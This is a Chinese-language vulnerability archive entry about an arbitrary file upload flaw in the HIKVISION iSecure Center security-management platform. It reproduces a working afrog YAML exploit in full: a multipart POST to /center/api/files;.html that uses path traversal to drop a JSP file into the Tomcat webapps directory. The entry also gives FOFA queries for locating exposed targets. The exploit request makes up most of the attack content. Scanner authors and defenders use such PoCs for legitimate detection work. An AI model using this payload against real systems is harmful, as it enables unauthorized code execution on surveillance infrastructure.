---
title: 'hikvision-anfang-files-fileupload: HiKVISION 综合安防管理平台 files 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: Hikvision Anfang Files Fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-anfang-files-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/mu9fk1aTNrhus3tcrEvkulZ2etGz8NKYct75sdQ0UnX9irEASQNTTPSv-Z1uVIBn0KdbzLG-BU5fBXhamA5Xv6nplccTzHbtQEPVS-iYWuOSoHRsap5StAsdLaxuqEgehNsCJw4NXDSlJW9O6pSj17pqSK4
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/HIKVISION-%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-files-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/639514473
- https://stack.chaitin.com/vuldb/detail/2156b364-f35b-42ae-8035-3909d19e8f15
- https://www.hikvision.com/cn/support/CybersecurityCenter/SecurityNotices/2023-03/
- https://adm8n.github.io/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86isecure%20center%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://www.youxia.org/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://github.com/adminlove520/pocWiki/blob/main/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20files%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://github.com/Sweelg/HIKVISION_iSecure_Center-RCE
---

# hikvision-anfang-files-fileupload: HiKVISION 综合安防管理平台 files 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mu9fk1aTNrhus3tcrEvkulZ2etGz8NKYct75sdQ0UnX9irEASQNTTPSv-Z1uVIBn0KdbzLG-BU5fBXhamA5Xv6nplccTzHbtQEPVS-iYWuOSoHRsap5StAsdLaxuqEgehNsCJw4NXDSlJW9O6pSj17pqSK4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hikvision Anfang Files Fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HiKVISION 综合安防管理平台 files 接口存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件fofa: app="HIKVISION-综合安防管理平台"fofa: title="综合安防管理平台"

## PoC

```yaml
id: hikvision-anfang-files-fileupload

info:
  name: HiKVISION 综合安防管理平台 files 任意文件上传
  author: zan8in
  severity: critical
  verified: false
  description: |
    HiKVISION 综合安防管理平台 files 接口存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件
    fofa: app="HIKVISION-综合安防管理平台"
    fofa: title="综合安防管理平台"
  tags: hikvision,fileupload
  created: 2023/08/09

set:
  r1: randomLowercase(4)
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /center/api/files;.html
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"../../../../../../../../../../../opt/hikvision/web/components/tomcat85linux64.1/webapps/eportal/{{r1}}.jsp\"\r\n\
        Content-Type: application/zip\r\n\
        \r\n\
        <%out.print({{r2}} * {{r3}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"code":') && response.body.bcontains(b'"data":') && response.body.bcontains(b'"filename":')
expression: r0()
```

独立文件：[`pocs/2025/2025_hikvision-anfang-files-fileupload-hikvision-综合安防管理平台-files-任意文件上传.yaml`](../../pocs/2025/2025_hikvision-anfang-files-fileupload-hikvision-综合安防管理平台-files-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-anfang-files-fileupload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/HIKVISION-%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-files-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/639514473
- https://stack.chaitin.com/vuldb/detail/2156b364-f35b-42ae-8035-3909d19e8f15
- https://www.hikvision.com/cn/support/CybersecurityCenter/SecurityNotices/2023-03/
- https://adm8n.github.io/%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86isecure%20center%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://www.youxia.org/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://github.com/adminlove520/pocWiki/blob/main/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HiKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20files%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://github.com/Sweelg/HIKVISION_iSecure_Center-RCE
